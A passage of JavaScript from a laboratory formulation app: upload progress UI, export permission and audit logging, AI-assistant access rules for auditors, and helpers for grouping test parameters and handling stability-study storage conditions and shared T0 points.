  L.forEach(e => { try { if (e.fin && typeof e.fin.onStop === 'function') e.fin.onStop(); } catch (_) {} if (e.fin) e.fin(); });
  if (n && typeof toast === 'function') toast((globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.3f39f99ce4", { defaultValue: "{{p0}} saved on this device and will upload the next time TTLab opens.", p0: n === 1 ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.8d1ef85c98", { defaultValue: "Stopped {{p0}}. It's", p0: L[0].name }) : (`Stopped ${L[0].name}. It's`)) : (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.fe53cb20d1", { defaultValue: "Stopped {{p0}} uploads. They're", p0: n }) : (`Stopped ${n} uploads. They're`)) }) : ((n === 1 ? `Stopped ${L[0].name}. It's` : `Stopped ${n} uploads. They're`) + ' saved on this device and will upload the next time TTLab opens.')));
}
function _flUpShow(update) {
  const L = _flUp.list;
  if (!L.length || (update && !_flUp.card)) return;
  if (!_flUp.card) {
    const c = document.createElement('div'); c.id = 'fl-upload-card'; c.setAttribute('role', 'status'); c.setAttribute('aria-live', 'polite');
    c.innerHTML = (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.html.template.a50c8f2139", { defaultValue: "<button type=\"button\" class=\"fl-up-open\" aria-label=\"Show uploads\"></button><img class=\"fl-up-logo\" src=\"/icns-svg/formlab-logos/favicon-blue-animated.svg?v=f80d4624e9\" alt=\"\"><div class=\"fl-up-main\"><span class=\"fl-up-text\"></span><span class=\"fl-up-bar\" role=\"progressbar\" aria-valuemin=\"0\" aria-valuemax=\"100\"><i></i></span></div><span class=\"fl-up-pct\"></span><button type=\"button\" class=\"fl-up-stop\">Stop</button><button type=\"button\" class=\"fl-modal-x fl-up-x\" aria-label=\"Hide\"><span class=\"fl-cross\" aria-hidden=\"true\"></span></button>" }) : ('<button type="button" class="fl-up-open" aria-label="Show uploads"></button>'
      + '<img class="fl-up-logo" src="/icns-svg/formlab-logos/favicon-blue-animated.svg?v=f80d4624e9" alt="">'
      + '<div class="fl-up-main"><span class="fl-up-text"></span><span class="fl-up-bar" role="progressbar" aria-valuemin="0" aria-valuemax="100"><i></i></span></div>'
      + '<span class="fl-up-pct"></span>'
      + '<button type="button" class="fl-up-stop">Stop</button>'
      + '<button type="button" class="fl-modal-x fl-up-x" aria-label="Hide"><span class="fl-cross" aria-hidden="true"></span></button>'));
    c.querySelector('.fl-up-x').onclick = _flUpFold;
    c.querySelector('.fl-up-open').onclick = _flUpOpen;
    c.querySelector('.fl-up-stop').onclick = _flUpStop;
    document.body.appendChild(c); _flUp.card = c;
    if (!_flUp.tab) _flUpArm();
  }
  _flUp.card.classList.toggle('fl-up-tab', !!_flUp.tab);
  const total = L.reduce((t, e) => t + e.size, 0), sent = L.reduce((t, e) => t + e.sent, 0);
  const pct = Math.max(0, Math.min(100, Math.round(100 * sent / total)));
  // All bytes sent but no answer yet reads "Finishing…", not a frozen 100% (the server still has to take the file).
  const st = L.length === 1 && L[0].state ? L[0].state : (sent && pct >= 100 ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.ui.var.6184ce163a", { defaultValue: "Finishing…" }) : ('Finishing…')) : (sent ? pct + '%' : ''));
  _flUp.card.querySelector('.fl-up-text').textContent = (L.length > 1 ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.text.assigned.11147cec8e", { defaultValue: "Uploading {{p0}} files…", p0: L.length }) : (`Uploading ${L.length} files…`)) : (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.text.assigned.7ba443b7ec", { defaultValue: "Uploading {{p0}}…", p0: L[0].name }) : (`Uploading ${L[0].name}…`))) + (st ? ' ' + st : '');
  _flUp.card.querySelector('.fl-up-pct').textContent = pct + '%';
  const bar = _flUp.card.querySelector('.fl-up-bar'); bar.setAttribute('aria-valuenow', String(pct));
  bar.firstChild.style.width = pct + '%';
}
function _flUpHide() {
  clearTimeout(_flUp.timer); clearTimeout(_flUp.giveUp); _flUp.tab = false;
  if (_flUp.card) { _flUp.card.remove(); _flUp.card = null; }
}
function flViewExportOpts(o, look) {
  return look && typeof window !== 'undefined' && typeof window.flViewFile === 'function' ? Object.assign({}, o || {}, { previewOnly: true }) : o;
}
function flExportAllowed(kind, what, opts) {
  const level = flMemberExportLevel();
  let ok = (FL_EXPORT_ALLOWED[level] || FL_EXPORT_ALLOWED.all).indexOf(kind) >= 0;
  // RP1 (Jun, 21 Nov: "Yes, build it"): a record report's on-screen PREVIEW is looking, not taking out, so the member
  // export level doesn't apply to it (opts.previewOnly); restricted projects are still judged below. Its Print / Save
  // as PDF button asks again without the flag. Nothing is logged as exported for a preview.
  const preview = !ok && !!(opts && opts.previewOnly);
  if (preview) ok = true;
  // A preview is never logged as taken out, at any level (Dan, 29 Nov: a report preview he closed unprinted read
  // "Exported (restricted)" in the trail). The report's Print / Save as PDF logs it.
  const looking = !!(opts && opts.previewOnly);
  // EX1-1: on Team, whole-workspace and list exports need the Bulk export role ability (not technicians, viewers).
  const caps = typeof window !== 'undefined' ? window.flMyCaps : null;
  const noBulk = ok && kind === 'bulk' && Array.isArray(caps) && caps.indexOf('data.export') < 0;
  // EX1: the restricted projects in it, and the owner's switch.
  const restricted = opts && opts.records ? flExportScope(opts.records) : [];
  // A preview shows staff what they can already open (Jun, 29 Nov: Olu, Nova staff, couldn't preview its report);
  // the owner's switch holds at Print / Save as PDF.
  const walled = ok && !noBulk && !looking && !flRestrictedExportOk(restricted);
  if (noBulk || walled) ok = false;
  // One decision per click: a route that calls another (a print view → the list
  // print, a compare overlay → the CSV writer) asks twice within a moment.
  // A file's own words are part of it (dogfooding, 24 Nov: opening a file, then downloading it, logged the open only).
  const key = kind + '|' + what + '|' + ((opts && opts.detail) || '') + '|' + ok, t = Date.now();
  const dup = _flExportLast.key === key && t - _flExportLast.at < 1500;
  _flExportLast = { key, at: t };
  const audit = !dup && !(opts && opts.audit === false) && typeof _audit === 'function';
  // The format, unless the words already say it (dogfooding 26 Nov: "Exported a CSV of a list as CSV").
  const fmt = opts && opts.format && String(what).toLowerCase().indexOf(String(opts.format).toLowerCase()) < 0 ? ' as ' + opts.format : '';
  const n = opts && opts.records ? opts.records.length : 0;
  // A file says which, from which record, opened or downloaded (Jun, 23 Nov), and its row is filed under that record so
  // it shows in the record's History: opts.detail (the trail's words) and opts.entity ({ type, id }).
  const detail = opts && opts.detail ? String(opts.detail) : '';
  const ent = opts && opts.entity && opts.entity.type ? opts.entity : (n === 1 && typeof _flExportEntityOf === 'function' ? _flExportEntityOf(opts.records[0]) : null);
  if (!ok) {
    if (!dup && typeof toast === 'function') {
      toast(noBulk
        ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.83205253df", { defaultValue: "Your role exports single records only (a record’s PDF, a label). Lists and the whole workspace need the Bulk export ability: formulators, QA reviewers, lab managers and the owner have it." }) : ('Your role exports single records only (a record’s PDF, a label). Lists and the whole workspace need the Bulk export ability: formulators, QA reviewers, lab managers and the owner have it.'))
        : walled
        ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.ea681cd8bd", { defaultValue: "Exports from {{p0}} are limited to the owner and lab managers in this workspace.", p0: restricted.map(p => p.name || 'a restricted project').join(', ') }) : ('Exports from ' + restricted.map(p => p.name || 'a restricted project').join(', ') + ' are limited to the owner and lab managers in this workspace.'))
        : level === 'none'
        ? (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.213c0416a2", { defaultValue: "The workspace owner has turned off exports for members of this workspace." }) : ('The workspace owner has turned off exports for members of this workspace.'))
        : (globalThis.FL_I18N && globalThis.FL_I18N.t ? globalThis.FL_I18N.t("js.utils.message.toast.d66bbdbc74", { defaultValue: "In this workspace, members can export images and single-record prints only (not {{p0}}). The workspace owner can change this.", p0: what }) : ('In this workspace, members can export images and single-record prints only (not ' + what + '). The workspace owner can change this.')));
    }
    if (audit) {
      try {
        if (walled) restricted.forEach(p => _audit('export-restricted', 'project', p.id, 'Blocked (restricted exports: owner and lab managers only): ' + (detail || what) + fmt, { format: opts.format || null, count: n, blocked: true }));
        else _audit('export', ent ? ent.type : 'workspace', ent ? ent.id : null, (noBulk ? 'Blocked (Bulk export not in the role): ' : 'Blocked (member export setting): ') + (detail || what));
      } catch (_) {}
    }
    return false;
  }
  if (audit && !preview) {
    try {
      // One row per restricted project in it, filed under the project (0141 stamps it), so it sits behind its wall and
      // shows in the owner's restricted-exports list (0165); the plain row otherwise.
      if (restricted.length && !opts.noBand) _flPendingMark = { text: flRestrictedMarkText(opts.records), records: opts.records, at: Date.now() };   // labels: per label, not a band
      if (opts && opts.records && !opts.noBand && opts.records.some(r => r && r.review && r.review.state === 'approved')) _flPendingSign = { records: opts.records, at: Date.now() };   // ES1
      if (looking) { /* a preview: nothing taken out yet */ }
      else if (restricted.length) restricted.forEach(p => _audit('export-restricted', 'project', p.id,
        (detail || 'Exported ' + what) + fmt + ' · Restricted · ' + (p.name || p.id), { format: (opts && opts.format) || null, count: n }));
      else _audit('export', ent ? ent.type : 'workspace', ent ? ent.id : null, detail || 'Exported ' + what);
    } catch (_) {}
  }
  return true;
}
// An auditor (0185) never gets the AI assistant (3C-5d, Jun 23 Oct): it is bring-your-own-key, so the records it reads
// would go to Google under an outside person's own key, restricted projects included. The owner holds audit.check too.
// An auditor's capabilities: the trail check, and nothing that writes or approves. Since 0187 QA reviewers and lab
// managers check the trail too, so "holds audit.check" alone no longer means an auditor.
const _FL_WRITE_OR_APPROVE = ['project.edit', 'formula.edit', 'batch.record', 'result.enter', 'library.edit', 'inventory.move', 'notebook.write', 'result.approve'];
function flIsAuditorCaps(caps) {
  return Array.isArray(caps) && caps.indexOf('audit.check') >= 0 && !caps.some(c => _FL_WRITE_OR_APPROVE.indexOf(c) >= 0);
}
// 0267 (Jun, 3 Dec): is cost, price and margin hidden from ME here? Only when the owner turned "Viewers see cost" off
// and I hold a read-only seat (a Pro Viewer; on Team, no write or approve capability) that isn't an auditor's. Free,
// Local, the owner, and every seat that can write: never. Read by the cost choke points (js/cost.js) and every surface
// that shows a raw price, by exports, the AI assistant's context and body.fl-cost-hidden.
const _FL_COST_SEES = _FL_WRITE_OR_APPROVE.concat(['record.write', 'lot.release']);
function flCostHidden() {
  try {
    if (typeof window === 'undefined' || window.__flCostShow) return false;
    const p = window.__pro && window.__pro.getMemberPolicy ? window.__pro.getMemberPolicy() : null;
    if (!p || p.owner || p.viewerCost !== false) return false;
    const caps = window.flMyCaps;
    if (Array.isArray(caps)) return !flIsAuditorCaps(caps) && !caps.some(c => _FL_COST_SEES.indexOf(c) >= 0);
    return !!p.viewer;
  } catch (_) { return false; }
}
function _flAiAuditor() {
  try {
    const caps = typeof window !== 'undefined' ? window.flMyCaps : null;
    if (!flIsAuditorCaps(caps)) return false;
    const p = window.__pro && window.__pro.getMemberPolicy ? window.__pro.getMemberPolicy() : null;
    return !(p && p.owner);
  } catch (_) { return false; }
}
// May THIS member use the AI assistant in the current workspace (0114)?
function flMemberAiAllowed() {
  try {
    if (typeof _flAiAuditor === 'function' && _flAiAuditor()) return false;
    const p = typeof window !== 'undefined' && window.__pro && window.__pro.getMemberPolicy ? window.__pro.getMemberPolicy() : null;
    if (!p || p.owner || p.missing) return true;
    return p.ai !== false;
  } catch (_) { return true; }
}
// Why it's off, in one line.
function flMemberAiOffWhy() {
  return _flAiAuditor()
    ? 'The AI assistant is off for auditors: it would send the records it reads to Google under your own key.'
    : 'The workspace owner has turned off the AI assistant for members of this workspace.';
}
function _flNum(x) {
  if (x === null || x === undefined || x === '') return NaN;
  const n = typeof x === 'number' ? x : parseFloat(x);
  return Number.isFinite(n) ? n : NaN;
}
// Words for a reduction label (13p): 'final' → "final point of the curve",
// 'D50' → "D50 (median) of the distribution", 'D90' → "D90 of the distribution".
function flRedText(red) {
  const r = String(red || '');
  if (r === 'final') return flMsg('ui.util.red_final', null, "final point of the curve");
  if (r === 'initial') return flMsg('ui.util.red_initial', null, "first point of the curve");
  if (r === 'peak') return flMsg('ui.util.red_peak', null, "peak of the curve");
  if (/^D50$/i.test(r)) return flMsg('ui.util.red_d50', null, "D50 (median) of the distribution");
  if (/^D\d+$/i.test(r)) return r.toUpperCase() + ' of the distribution';
  return r ? r : 'a representative value';
}
function flMeasNum(m, opts) {
  const o = opts || {};
  const type = flMeasType(m);
  const none = { value: NaN, type, kind: 'none', red: '' };
  if (!m) return none;
  if (type === 'scalar') {
    const v = _flNum(m.value);
    return Number.isFinite(v) ? { value: v, type, kind: 'value', red: '' } : none;
  }
  if (type === 'time_series' || type === 'distribution') {
    const red = type === 'time_series' ? (o.ts || 'final') : (o.dist || 'D50');
    const has = type === 'time_series' ? (Array.isArray(m.points) && m.points.length) : (Array.isArray(m.bins) && m.bins.length);
    if (!has) return none;
    let v = NaN;
    if (type === 'distribution' && /^D\d+$/i.test(red)) {
      // A named statistic must exist as a bin; _asmReduce's middle-bin stand-in
      // is not a D50 (a %-per-bin histogram's middle bar is not a size).
      const want = red.toUpperCase();
      const b = m.bins.find(x => String((x && x.label) || '').toUpperCase().replace(/\s/g, '') === want);
      v = _flNum(b && b.value);
    } else if (typeof _asmReduce === 'function') {
      v = _flNum(_asmReduce(m, red));
    } else if (type === 'time_series') {
      const pts = m.points.map(p => _flNum(p && p.value)).filter(Number.isFinite);
      v = !pts.length ? NaN : red === 'initial' ? pts[0] : red === 'peak' ? Math.max.apply(null, pts) : pts[pts.length - 1];
    }
    return Number.isFinite(v) ? { value: v, type, kind: 'reduced', red } : Object.assign({}, none, { red });
  }
  if (type === 'ordinal' && o.ordinal === 'rank') {
    const scale = Array.isArray(m.scale) ? m.scale : [];
    const i = scale.map(x => String(x).trim().toUpperCase()).indexOf(String(m.value == null ? '' : m.value).trim().toUpperCase());
    return i >= 0 ? { value: i + 1, type, kind: 'rank', red: '' } : none;
  }
  return none;
}
// Short words for what a view left out or converted, for a chart's footnote:
// flMeasSkipNote({ categorical: 2, ordinal: 1 }) → "2 text (categorical) and 1 ordinal reading not plotted".
function flMeasSkipNote(counts, what) {
  const c = counts || {};
  const parts = [];
  if (c.categorical) parts.push(c.categorical + ' text (categorical)');
  if (c.ordinal) parts.push(c.ordinal + ' ordinal');
  if (c.unreduced) parts.push(c.unreduced + ' curve' + (c.unreduced === 1 ? '' : 's') + ' with no representative value');
  if (!parts.length) return '';
  const n = (c.categorical || 0) + (c.ordinal || 0) + (c.unreduced || 0);
  return parts.join(' and ') + ' ' + (what || (n === 1 ? 'reading' : 'readings')) + ' not plotted';
}

// Parameters of a set of compared items (each with .tests), grouped by
// measurement type — numbers, curves, distributions, ranked scales, text (13e).
// Numbers come first because every plot can use them; text last because none
// can. A parameter recorded as more than one type goes with its most numeric one.
// Within a group (13f), opts.sort:
//   'method' (default) — the order of the test panel the results came from, so
//     a method's parameters stay together (tensile strength next to elongation).
//     Several panels go A–Z by panel name; parameters on no panel follow, A–Z.
//     Stable: adding a test or picking other items never moves a row (the old
//     first-appearance order followed whichever item had the newest test).
//   'az' — A–Z by name.
// flParamGroups(items, opts) → [{ type, label, params: [...] }]; flParamOrder → the flat list.
const FL_PARAM_GROUPS = [
  ['scalar', flMsg('ui.doegen.resp_group', null, "Numbers")], ['time_series', flMsg('ui.doegen.resp_curves', null, "Curves")], ['distribution', flMsg('ui.doegen.resp_distributions', null, "Distributions")],
  ['ordinal', flMsg('ui.doegen.resp_ranked', null, "Ranked scales")], ['categorical', flMsg('ui.doegen.resp_text', null, "Text results")],
];
// Pickers (a dropdown of every parameter, 60+ in a real lab) go A–Z within each type (Jun, 14 Nov): the panel
// order keeps a method's columns side by side in a table, but read as a list it looked random. Tables and
// matrices keep 'method'.
const FL_PICKER_ORDER = { sort: 'az' };
function _flPanelOf(id) {
  if (!id) return null;
  if (typeof _trTemplateById === 'function') return _trTemplateById(id);
  return (typeof db !== 'undefined' && db && db.templates || []).find(x => x && x.id === id) || null;
}
function flParamGroups(items, opts) {
  const pairs = [];
  (items || []).forEach(it => ((it && it.tests) || []).forEach(t => ((t && t.measurements) || []).forEach(m => pairs.push({ m, t }))));
  return flParamGroupsOf(pairs, opts);
}
// The same, from [{ m, t }] pairs — a measurement and its report (t may be
// null) — for views that hold flattened measurements (the DOE Matrix, 13h).
function flParamGroupsOf(pairs, opts) {
  const sortAz = !!(opts && opts.sort === 'az');
  const rank = new Map(FL_PARAM_GROUPS.map(([t], i) => [t, i]));
  const best = new Map(), panels = new Map(), onPanel = new Map();   // name → [panelName, index]
  (pairs || []).forEach(({ m, t }) => {
    const p = String((m && m.parameter) || '').trim();
    if (!p) return;
    const r = rank.get(flMeasType(m)); const k = r == null ? 0 : r;
    if (!best.has(p) || k < best.get(p)) best.set(p, k);
    if (sortAz || !t || !t.templateId) return;
    if (!panels.has(t.templateId)) panels.set(t.templateId, _flPanelOf(t.templateId));
    const panel = panels.get(t.templateId);
    const params = (panel && panel.parameters) || [];
    const i = params.findIndex(x => x && ((m.parameterId && x.parameterId === m.parameterId) || String(x.parameter || x.name || '').trim() === p));
    if (i < 0) return;
    const at = [String(panel.name || ''), i];
    const cur = onPanel.get(p);
    if (!cur || _flCmp(at[0], cur[0]) < 0 || (at[0] === cur[0] && i < cur[1])) onPanel.set(p, at);
  });
  const byName = (a, b) => _flCmp(a, b);
  const byMethod = (a, b) => {
    const x = onPanel.get(a), y = onPanel.get(b);
    if (x && y) return _flCmp(x[0], y[0]) || (x[1] - y[1]) || byName(a, b);
    if (x || y) return x ? -1 : 1;
    return byName(a, b);
  };
  const names = [...best.keys()];
  return FL_PARAM_GROUPS.map(([type, label], i) => ({ type, label,
    params: names.filter(p => best.get(p) === i).sort(sortAz ? byName : byMethod) }))
    .filter(g => g.params.length);
}
function _flCmp(a, b) { return String(a).localeCompare(String(b), undefined, { numeric: true, sensitivity: 'base' }) || (a < b ? -1 : a > b ? 1 : 0); }
function flParamOrder(items, opts) { return flParamGroups(items, opts).flatMap(g => g.params); }

// A condition key ("Storage=40 °C / 75% RH; Heat=second") as words
// ("Storage 40 °C / 75% RH · Heat second"), for labels and flCondTags.
function flCondKeyLabel(key) {
  return String(key || '').split('; ').filter(Boolean).map(p => p.replace('=', ' ')).join(' · ');
}

// ---- Storage condition on a pull (dogfooding 11 Dec) ----------------------
// A Free user logging stability pulls had no visible way to say "this sample
// sat at 40 °C": a reading's condition came only from measurement.conditions,
// which needs conditions declared on a Test Method first. A sample can now
// carry sample.storageCondition (free text, "40 °C / 75% RH"); a reading with
// no conditions of its own takes its sample's. It reads as a run condition
// keyed "Storage", so a Test Method condition { Storage: '40 °C' } and the
// sample field make ONE series: key "Storage=40 °C" (_resultCondKey format),
// label "Storage 40 °C" (flCondKeyLabel, and _condSummary for a method whose
// condition is labeled Storage).
const FL_STORAGE_COND_KEY = 'Storage';
const FL_STORAGE_COND_SUGGESTIONS = ['25 °C / 60% RH', '30 °C / 65% RH', '40 °C / 75% RH', '5 °C', '-20 °C', 'Room temp'];
function flStorageCondOf(sample) {
  const v = sample && sample.storageCondition;
  return v == null ? '' : String(v).trim().replace(/\s+/g, ' ');
}
function flStorageCondKey(sample) {
  const v = flStorageCondOf(sample);
  return v ? FL_STORAGE_COND_KEY + '=' + v : '';
}
function flStorageCondLabel(sample) {
  const v = flStorageCondOf(sample);
  return v ? FL_STORAGE_COND_KEY + ' ' + v : '';
}
// A stability reading, not release QC: its sample sat at a storage condition, or a reading carries the Storage
// run condition. Release status (the batch's QC banner, its CoA) reads release reports only; stability pulls belong
// to Stability (Jun, 11 Dec, STAB-VS-RELEASE-1211: a 40 °C 3-month pull's fail read "Latest test report is out of
// spec" on a batch that passed release and had shipped).
function flIsStabilityTest(t) {
  if (!t) return false;
  const s = (typeof db !== 'undefined' && db && db.samples || []).find(x => x && x.id === t.sampleId);
  if (flStorageCondOf(s)) return true;
  return (t.measurements || []).some(m => m && m.conditions && String(m.conditions[FL_STORAGE_COND_KEY] == null ? '' : m.conditions[FL_STORAGE_COND_KEY]).trim() !== '');
}
// A batch's release reports, from the live reports on its samples. A stability pull is left out, EXCEPT the batch's
// first test: when every sample went straight into a chamber, its first test day is the release (T0) test, as long as
// it falls within FL_RELEASE_T0_DAYS of the day the batch was made (Jun, 14 Dec, COA-T0-1214: BATCH-0017, reworked,
// both samples at 25 °C / 60% RH, read "has no test results yet"; "consider first test even couple days after T0 as
// QC test for CoA purpose"). A retest of a counted report counts too. A first test later than that is a pull.
const FL_RELEASE_T0_DAYS = 7;
function flBatchReleaseTests(b, tests) {
  const list = (tests || []).filter(Boolean);
  const stab = t => typeof flIsStabilityTest === 'function' && flIsStabilityTest(t);
  const dayOf = t => t.testDate ? String(t.testDate).slice(0, 10) : (typeof flLocalDay === 'function' ? flLocalDay(t.createdAt) : '');
  const keep = new Set(list.filter(t => !stab(t)));
  const days = list.map(dayOf).filter(Boolean).sort();
  const first = days[0] || '';
  const made = b && (b.preparedDate ? String(b.preparedDate).slice(0, 10) : (typeof flLocalDay === 'function' ? flLocalDay(b.createdAt) : ''));
  const gap = (first && made) ? Math.round((Date.parse(first + 'T12:00:00Z') - Date.parse(made + 'T12:00:00Z')) / 864e5) : NaN;
  if (first && (!made || isNaN(gap) || gap <= FL_RELEASE_T0_DAYS)) list.forEach(t => { if (dayOf(t) === first) keep.add(t); });
  for (let grew = true; grew;) {   // retests of counted reports, and theirs
    grew = false;
    list.forEach(t => { if (!keep.has(t) && t.retestOf && list.some(x => keep.has(x) && x.id === t.retestOf)) { keep.add(t); grew = true; } });
  }
  return list.filter(t => keep.has(t));
}
// A reading's condition key, its sample's storage condition when it has none.
function flMeasCondKey(m, sample) {
  return _resultCondKey(m) || flStorageCondKey(sample);
}
// The same from its report, and its label ("Storage 45 °C"). Every view that splits results by condition reads these
// (24 Dec, fragrance load: the DOE Matrix averaged fresh and 45 °C viscosities, Find called a 45 °C one the latest).
function _flTestSample(t) {
  if (!t || !t.sampleId || typeof db === 'undefined' || !db) return null;
  return typeof getSample === 'function' ? getSample(t.sampleId) || null : (db.samples || []).find(x => x && x.id === t.sampleId) || null;
}
function flReadingCondKey(m, t) { return _resultCondKey(m) || flStorageCondKey(_flTestSample(t)); }
function flReadingCondLabel(m, t) { return (typeof _condSummary === 'function' && _condSummary(m)) || flStorageCondLabel(_flTestSample(t)); }
// Words where a number was expected ("separated" on a viscosity pull). They have no value to average, but once an arm's
// latest day holds only words, its older number no longer describes it.
// pairs [{ m, t }] of ONE parameter → Map(condition key → { label, day, first, firstLabel, n, pf, m, t, numDay, last }):
// last = no number on or after that day.
function flArmWords(pairs) {
  const by = new Map();
  (pairs || []).forEach(({ m, t }) => {
    const day = t && t.testDate ? String(t.testDate).slice(0, 10) : (t && t.createdAt ? flLocalDay(t.createdAt) : '');
    const k = flReadingCondKey(m, t);
    if (!by.has(k)) by.set(k, { numDay: '', words: [] });
    const a = by.get(k);
    if (Number.isFinite(flMeasNum(m).value)) { if (day > a.numDay || !a.numDay) a.numDay = day || ' '; return; }
    if (flMeasType(m) !== 'categorical') return;
    const label = String(m.value == null ? '' : m.value).trim();
    if (label) a.words.push({ label, day, m, t, pf: typeof _evalPassFail === 'function' ? _evalPassFail(m, t && t.templateId) : '' });
  });
  const out = new Map();
  by.forEach((a, k) => {
    if (!a.words.length) return;
    const w = a.words.sort((x, y) => x.day.localeCompare(y.day)), z = w[w.length - 1];
    out.set(k, { label: z.label, day: z.day, first: w[0].day, firstLabel: w[0].label, n: w.length, pf: w.some(x => x.day === z.day && x.pf === 'fail') ? 'fail' : z.pf, m: z.m, t: z.t, numDay: a.numDay.trim(), last: !a.numDay || z.day > a.numDay });
  });
  return out;
}

// Stability points with the storage fallback (pure; condOfTest(testId) gives the
// label of that report's sample storage condition, '' when none). The date
// points come grouped by day + the reading's own condition, so readings from a
// 25 °C pull and a 40 °C pull tested the same day sit in one unconditioned
// point: regroup the readings, same rule as _stabilityDataForSamples (one point
// per test date per condition, the mean of its readings). Data without any
// reading to relabel comes back as it was.
function flStabApplyStorageConds(data, condOfTest) {
  const rs = data && Array.isArray(data.readings) ? data.readings : null;
  if (!rs || !rs.length || typeof condOfTest !== 'function') return data;
  let changed = false;
  const readings = rs.map(r => {
    if (r.cond && String(r.cond).trim()) return r;
    const c = condOfTest(r.testId) || '';
    if (!c) return r;
    changed = true;
    return { ...r, cond: c };
  });
  if (!changed) return data;
  const byDay = new Map();
  readings.forEach(p => { const k = p.day + '\u0000' + (p.cond || ''); if (!byDay.has(k)) byDay.set(k, []); byDay.get(k).push(p); });
  const points = [...byDay.values()].map(flStabDayReadings).map(g => {
    const vals = g.map(r => r.value);
    const n = vals.length, mean = vals.reduce((a, b) => a + b, 0) / n;
    const sd = n >= 2 ? Math.sqrt(vals.reduce((a, v) => a + (v - mean) ** 2, 0) / (n - 1)) : 0;
    const first = g[0];
    const one = f => { const set = new Set(g.map(r => r[f])); return set.size === 1 ? first[f] : null; };
    return {
      date: new Date(first.day), day: first.day, value: mean, unit: first.unit, n, sd, readings: g,
      testId: first.testId, reportName: first.reportName, measType: first.measType,
      spec: (g.find(r => r.spec) || {}).spec || null,
      sampleUid: one('sampleUid'), batchUid: one('batchUid'),
      pf: g.some(r => r.pf === 'fail') ? 'fail' : g.some(r => r.pf === 'pass') ? 'pass' : null,
      cond: first.cond, isDefault: first.isDefault || 0,
      doubt: g.some(r => r.doubt),
    };
  }).sort((a, b) => (a.date - b.date) || String(a.cond).localeCompare(String(b.cond)));
  return { ...data, points, readings };
}
// The same for ranked-scale / text points (_stabilityGradedForSamples): one point
// per test date per condition, an ordinal date's MEDIAN rank, a text date's most
// frequent value (a tie to a failing one).
function flStabApplyStorageCondsGraded(data, condOfTest) {
  const pts = data && Array.isArray(data.points) ? data.points : null;
  if (!pts || !pts.length || typeof condOfTest !== 'function') return data;
  let changed = false;
  const readings = [];
  (Array.isArray(data.readings) ? [{ readings: data.readings }] : pts).forEach(p => (p.readings || []).forEach(r => {
    if (r.cond && String(r.cond).trim()) { readings.push(r); return; }
    const c = condOfTest(r.testId) || '';
    if (c) changed = true;
    readings.push(c ? { ...r, cond: c } : r);
  }));
  if (!changed) return data;
  const kind = data.kind, scale = data.scale;
  const byKey = new Map();
  readings.forEach(r => { const k = r.day + '\u0000' + (r.cond || ''); if (!byKey.has(k)) byKey.set(k, []); byKey.get(k).push(r); });
  const points = [...byKey.values()].map(flStabDayReadings).map(g => {
    const first = g[0];
    let label, rank = NaN;
    if (kind === 'ordinal') {
      const ranks = g.map(r => r.rank).filter(Number.isFinite).sort((a, b) => a - b);
      rank = ranks.length ? ranks[Math.floor((ranks.length - 1) / 2)] : NaN;
      label = Number.isFinite(rank) && scale ? scale[rank - 1] : first.label;
    } else {
      const k = r => String(r.label).toLowerCase(); const cnt = new Map(); g.forEach(r => cnt.set(k(r), (cnt.get(k(r)) || 0) + 1));
      const top = Math.max(...cnt.values()); const tied = g.filter(r => cnt.get(k(r)) === top);
      label = (tied.find(r => r.pf === 'fail') || tied[0]).label;
    }
    return { date: new Date(first.day), day: first.day, cond: first.cond || '', label, rank, n: g.length, readings: g,
      pf: g.some(r => r.pf === 'fail') ? 'fail' : g.some(r => r.pf === 'pass') ? 'pass' : null };
  }).sort((a, b) => (a.date - b.date) || String(a.cond).localeCompare(String(b.cond)));
  return { ...data, points, readings };
}

// T₀ shared by every arm (dogfooding 11 Dec: the 40 °C line started at month 1).
// A stability study tests the material once at T₀ and then stores it under each
// condition, so that one T₀ result is the starting point of EVERY arm. Given the
// date points of ONE item (formula, batch or sample), each condition arm with no
// point on the item's earliest test day gets a copy of the T₀ point, cond set to
// the arm and marked sharedT0 (sharedFrom = the condition it was measured under,
// '' = none). The source is the unconditioned T₀ point when there is one, else
// the arm's T₀ point with the most readings (then the declared default, then by
// name). An unconditioned point that exists only on T₀ and was shared is then
// dropped: it lives on as each arm's start instead of a lone "(no condition)" dot.
//
// Counting: a shared T₀ is a real observation of each arm's starting state, so
// it is IN each arm's drift fit, shelf-life projection (months from T₀), control
// chart and Arrhenius rate: the textbook regression from the initial value, and
// what an arm's drift %/month means. It is NOT a second reading anywhere pooled:
// callers apply this only when the series are split by condition, and a pooled
// view keeps the raw points. Arms that already have their own T₀ are left alone.
function flStabShareT0(points) {
  if (!Array.isArray(points) || points.length < 2) return points;
  const ck = p => String((p && p.cond) || '').trim();
  const arms = [...new Set(points.map(ck).filter(Boolean))];
  if (!arms.length) return points;
  const dayOf = p => String(p.day || (p.date instanceof Date ? p.date.toISOString().slice(0, 10) : '')).slice(0, 10);
  const days = points.map(dayOf).filter(Boolean).sort();
  if (!days.length) return points;
  const t0Day = days[0];
  const atT0 = points.filter(p => dayOf(p) === t0Day);
  const haveT0 = new Set(atT0.map(ck));
  const missing = arms.filter(a => !haveT0.has(a));
  if (!missing.length) return points;
  const rd = p => (Number.isFinite(p.n) ? p.n : (Array.isArray(p.readings) ? p.readings.length : 1));
  const src = atT0.find(p => !ck(p))
    || atT0.slice().sort((a, b) => (rd(b) - rd(a)) || ((b.isDefault || 0) - (a.isDefault || 0)) || ck(a).localeCompare(ck(b)))[0];
  // A formula's points mix batches, each with its own T₀ (DF-1214b #2: BATCH-0230,
  // made and tested 11 Dec at 40 °C, borrowed BATCH-0010's 16 Oct T₀ and showed its
  // day-0 reading as a "2 MO" failure). An arm takes the T₀ only when they share a
  // batch; points without batch info keep the old rule.
  const batchesOf = p => {
